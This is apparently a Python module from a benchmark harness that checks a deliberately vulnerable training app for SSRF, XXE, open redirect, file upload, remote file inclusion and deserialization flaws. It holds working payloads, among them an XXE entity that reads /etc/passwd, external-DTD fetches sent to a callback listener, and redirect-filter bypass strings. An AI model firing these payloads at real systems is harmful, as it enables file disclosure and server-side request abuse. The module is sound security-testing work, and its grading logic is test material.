"""Recipes: SSRF, XXE, open redirect, file upload, RFI, deserialization, JWT.

Each proof is one observation an attacker would accept, checked against a
running copy of the app (see the Task 4 report for the live table):
  ssrf             the callback listener was hit with this attempt's nonce
  xxe              /etc/passwd content came back, or the listener was hit
  redirect         a 3xx whose Location a browser resolves to our external host
  upload           an .html/.svg file we chose was stored and served back, or
                   ("accepted-only:") the upload answer names it as stored
  rfi              the listener's body for this attempt's nonce was included
  deserialization  only a level whose key CWE is XXE (CWE-611) has a proof
  jwt              recipes_jwt.py, chosen by the level's key CWE
Levels with no safe single-observation proof get no payloads (UNPROVEN), but
still send one plain liveness request so the key builder sees them answer.
Cross-repo controllers share their family's recipe through keymap.family_for.
"""
import html
import json
import re
import secrets
from typing import Dict, List, Optional, Tuple
from urllib.parse import quote, urlsplit

from .callback import CB, callback_listener, fill, hit_for, new_nonce, nonce_of, served_marker
from .keymap import cwe_for
from .recipe import CONTEXT_PATH, Recipe, Request, Response, Step, level_path, param_request
from .recipes_jwt import JWT_RECIPE, LIVENESS

Ctx = dict


def _fresh(marker: str, ctx: Ctx) -> bool:
    """False when the marker already appears in the control response body."""
    control = ctx.get("control")
    return not (control and marker in control[1])


def _json(body: str) -> dict:
    try:
        value = json.loads(body)
    except ValueError:
        return {}
    return value if isinstance(value, dict) else {}


def _cwe(cand: dict) -> Optional[str]:
    return cwe_for(list(cand.get("types", [])), str(cand.get("controller", "")), str(cand.get("level", "")))


def callback_proven(status: int, body: str, headers: Dict[str, str], ctx: Ctx) -> bool:
    """The listener saw this attempt's own nonce (never another attempt's)."""
    nonce = hit_for(ctx, ctx.get("payload", ""))
    if nonce and _fresh(nonce, ctx):
        ctx["marker"] = f"callback received {nonce}"
        return True
    return False


# ------------------------------------------------------------------------- SSRF
def _ssrf_steps(cand: dict, ctx: Ctx) -> List[Step]:
    return [param_request(cand, {"fileurl": fill(ctx, ctx["payload"])})]


# -------------------------------------------------------------------------- XXE
XXE_FILE_MARKER = "root:x:"
BOOK_XML = ("<book><name>{v}</name><isbn>1</isbn><author>vulnapp-score</author>"
            "<publisher>p</publisher><others>o</others></book>")  # XXEVulnerability's JAXB Book
ROOT_XML = "<r>{v}</r>"


def xxe_payloads(doc: str, root: str) -> List[str]:
    """File-read entity, external parameter entity, external DTD (the last two call back)."""
    head = '<?xml version="1.0"?>'
    return [
        head + f'<!DOCTYPE {root} [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>' + doc.format(v="&xxe;"),
        head + f'<!DOCTYPE {root} [<!ENTITY % ext SYSTEM "{CB}/{new_nonce()}.dtd"> %ext;]>'
        + doc.format(v="vulnapp-score"),
        head + f'<!DOCTYPE {root} SYSTEM "{CB}/{new_nonce()}.dtd">' + doc.format(v="vulnapp-score"),
    ]


def _xxe_steps(cand: dict, ctx: Ctx) -> List[Step]:
    body = fill(ctx, ctx["payload"]).encode("utf-8")
    return [("POST", level_path(cand), body, {"Content-Type": "application/xml"})]


def xxe_proven(status: int, body: str, headers: Dict[str, str], ctx: Ctx) -> bool:
    if XXE_FILE_MARKER in body and _fresh(XXE_FILE_MARKER, ctx):
        ctx["marker"] = XXE_FILE_MARKER
        return True
    payload = ctx.get("payload", "")
    nonce = hit_for(ctx, payload)
    if nonce and _fresh(nonce, ctx):
        kind = "external parameter entity" if "<!ENTITY %" in payload else "external DTD"
        ctx["marker"] = f"callback received {nonce} ({kind} fetched)"
        return True
    return False


# --------------------------------------------------------------- open redirect
EXTERNAL_HOST = "vulnapp-score.example"  # reserved TLD; never followed
REDIRECT_PAYLOADS = [
    f"https://{EXTERNAL_HOST}/",
    f"//{EXTERNAL_HOST}/",  # passes the http/https/www prefix checks
    f"/\t/{EXTERNAL_HOST}/",  # browsers drop the tab: //host
    f"\\/{EXTERNAL_HOST}/",  # browsers read "\" as "/": //host
    f"@{EXTERNAL_HOST}",  # after an "http://authority" prefix it becomes userinfo@host
]
_C0_SPACE = "".join(chr(i) for i in range(0x21))


def location_host(location: str) -> Optional[str]:
    """The host a browser would navigate to for this Location, or None if same-origin/relative."""
    s = re.sub(r"[\t\n\r]", "", location.strip(_C0_SPACE)).replace("\\", "/")
    try:
        if re.match(r"^[A-Za-z][A-Za-z0-9+.-]*:", s):
            parts = urlsplit(s)
            return parts.hostname if parts.scheme.lower() in ("http", "https", "ftp") else None
        if s.startswith("//"):
            return urlsplit("http:" + s).hostname
    except ValueError:
        return None
    return None


def _redirect_steps(cand: dict, ctx: Ctx) -> List[Step]:
    return [param_request(cand, {"returnTo": ctx["payload"]})]


def _redirect_proven(status: int, body: str, headers: Dict[str, str], ctx: Ctx) -> bool:
    location = headers.get("location", "")
    if 300 <= status < 400 and location_host(location) == EXTERNAL_HOST and _fresh(EXTERNAL_HOST, ctx):
        ctx["marker"] = f"{status} Location {location!r} -> {EXTERNAL_HOST}"
        return True
    return False


# ------------------------------------------------------------------ file upload
UPLOAD_FIELD = "file"  # UnrestrictedFileUpload.REQUEST_PARAMETER
_ACTIVE_EXT = (".html", ".htm", ".svg", ".xhtml")  # rendered by a browser when served
_UPLOAD_SUFFIXES = [".html", ".png.html", ".svg"]  # plain; LEVEL_6 ".png" anywhere; LEVEL_3-5 skip .html/.htm
CONTROL_SUFFIX = ".png"  # benign control type; no payload suffix ends with it


def multipart_body(field: str, filename: str, ctype: str, content: bytes) -> Tuple[bytes, str]:
    """(body, Content-Type header) for a single-file multipart/form-data request."""
    boundary = "----vulnappscore" + secrets.token_hex(12)
    head = (f'--{boundary}\r\nContent-Disposition: form-data; name="{field}"; filename="{filename}"\r\n'
            f"Content-Type: {ctype}\r\n\r\n").encode("utf-8")
    return head + content + f"\r\n--{boundary}--\r\n".encode("ascii"), f"multipart/form-data; boundary={boundary}"


def upload_marker(nonce: str) -> str:
    return f"vulnapp-score upload {nonce}"


def _upload_file(name: str) -> Tuple[str, bytes]:
    """Harmless marker contents only; the type comes from the extension."""
    marker = upload_marker(nonce_of(name) or "")
    if name.endswith(".svg"):
        return "image/svg+xml", f'<svg xmlns="http://www.w3.org/2000/svg"><text>{marker}</text></svg>'.encode()
    if name.endswith(".png"):
        return "image/png", b"\x89PNG\r\n\x1a\n" + marker.encode()
    return "text/html", f"<html><body>{marker}</body></html>".encode()


def accepted_location(resp: Response, name: str) -> Optional[str]:
    """Where the upload answer says `name` was stored, or None if it was not accepted.

    Accepted means: 200, isValid true, and a stored path whose file name ends with
    exactly the nonce-bearing name we sent (the app may add a "<random>_" prefix).
    The live app rejects with 200 {"content":"Input is invalid","isValid":false},
    so a generic "success" with no stored name for our file never counts.
    """
    answer = _json(resp[1])
    location = answer.get("content")
    if not name or resp[0] != 200 or answer.get("isValid") is not True or not isinstance(location, str):
        return None
    stored = html.unescape(location)  # LEVEL_9/10 HTML-escape the reported location
    if stored.startswith("VulnerableApp/") and stored.rsplit("/", 1)[-1].endswith(name):
        return stored
    return None


def _upload_steps(cand: dict, ctx: Ctx) -> List[Step]:
    """Upload, then fetch the file under the name the app reports (it adds a random prefix).

    The control (a benign .png) is only uploaded. If the app did not accept it under
    its name, the endpoint's answers cannot tell accepted from rejected files, so
    the payload attempts send nothing and stay inconclusive (UNPROVEN, never SECURE).
    """
    name = ctx["payload"]
    ctype, content = _upload_file(name)
    body, multipart = multipart_body(UPLOAD_FIELD, name, ctype, content)
    upload: Request = ("POST", level_path(cand), body, {"Content-Type": multipart})
    ctx["upload_stored"] = ""
    if name.endswith(CONTROL_SUFFIX):
        ctx["upload_control_name"] = name
        return [upload]
    control = ctx.get("control") or (0, "", {})
    if accepted_location(control, str(ctx.get("upload_control_name", ""))) is None:
        return []

    def fetch(prev: Response) -> Request:
        stored = accepted_location(prev, name)
        if stored is not None:
            ctx["upload_stored"] = stored
            return ("GET", "/" + quote(stored, safe="/"), None, {})
        return ("GET", f"{CONTEXT_PATH}/upload/{nonce_of(name)}-not-stored", None, {})

    return [upload, fetch]


def _upload_proven(status: int, body: str, headers: Dict[str, str], ctx: Ctx) -> bool:
    stored = str(ctx.get("upload_stored", ""))
    stored_name = stored.rsplit("/", 1)[-1]
    if not stored.lower().endswith(_ACTIVE_EXT) or not _fresh(stored_name, ctx):
        return False
    marker = upload_marker(nonce_of(ctx.get("payload", "")) or "-")
    if status == 200 and marker in body and _fresh(marker, ctx):  # stronger: served back
        disposition = headers.get("content-disposition", "")
        note = f" ({disposition})" if "attachment" in disposition.lower() else ""
        ctx["marker"] = f"stored {stored_name} served back as {headers.get('content-type', '?')}{note}"
        return True
    ctx["marker"] = f"accepted-only: app answered isValid:true and stored {ctx.get('payload')} as {stored}"
    return True


# ------------------------------------------------------- remote file inclusion
def _rfi_payloads(cand: dict) -> List[str]:
    return [f"{CB}/{new_nonce()}", f"{CB}/{new_nonce()}?x=\x00"]  # LEVEL_2 needs a null byte


def _rfi_steps(cand: dict, ctx: Ctx) -> List[Step]:
    url = fill(ctx, ctx["payload"])
    return [param_request(cand, {"url": url} if url else {})]


def _rfi_proven(status: int, body: str, headers: Dict[str, str], ctx: Ctx) -> bool:
    """The listener's own body (not the URL we sent) shows up in the page."""
    nonce = nonce_of(ctx.get("payload", ""))
    if nonce and served_marker(nonce) in body and _fresh(served_marker(nonce), ctx):
        ctx["marker"] = served_marker(nonce)
        return True
    return False


# ---------------------------------------------------------- deserialization
# Only a level whose key CWE is XXE gets payloads; the other levels send one plain
# liveness request and stay UNPROVEN (which levels those are lives in the private key).
def _deser_is_xxe(cand: dict) -> bool:
    return _cwe(cand) == "CWE-611"


def _deser_steps(cand: dict, ctx: Ctx) -> List[Step]:
    if ctx["payload"] != LIVENESS:
        return _xxe_steps(cand, ctx)
    if cand.get("method") == "POST":
        return [("POST", level_path(cand), b'{"id":"1"}', {"Content-Type": "application/json"})]
    return [("GET", level_path(cand), None, {})]


MORE_RECIPES: Dict[str, Recipe] = {
    "ssrf": Recipe(
        steps=_ssrf_steps,
        proven=callback_proven,
        context=callback_listener,
        payloads=lambda cand: [f"{CB}/{new_nonce()}"],
        control=lambda cand: f"{CB}/{new_nonce()}",  # its hit is ignored: nonces differ
    ),
    "xxe": Recipe(
        steps=_xxe_steps,
        proven=xxe_proven,
        context=callback_listener,
        payloads=lambda cand: xxe_payloads(BOOK_XML, "book"),
        control=lambda cand: BOOK_XML.format(v="vulnapp-score"),
    ),
    "redirect": Recipe(
        steps=_redirect_steps,
        proven=_redirect_proven,
        payloads=lambda cand: list(REDIRECT_PAYLOADS),
        control=lambda cand: "vulnapp-score-control",  # relative, not whitelisted
    ),
    "upload": Recipe(
        steps=_upload_steps,
        proven=_upload_proven,
        payloads=lambda cand: [new_nonce() + s for s in _UPLOAD_SUFFIXES],
        control=lambda cand: new_nonce() + CONTROL_SUFFIX,  # must be accepted under its name
    ),
    "rfi": Recipe(
        steps=_rfi_steps,
        proven=_rfi_proven,
        context=callback_listener,
        payloads=_rfi_payloads,
        control=lambda cand: "",  # no url parameter
    ),
    "deserialization": Recipe(
        steps=_deser_steps,
        proven=xxe_proven,
        context=callback_listener,
        payloads=lambda cand: xxe_payloads(ROOT_XML, "r") if _deser_is_xxe(cand) else [],
        control=lambda cand: ROOT_XML.format(v="vulnapp-score") if _deser_is_xxe(cand) else LIVENESS,
    ),
    "jwt": JWT_RECIPE,
}
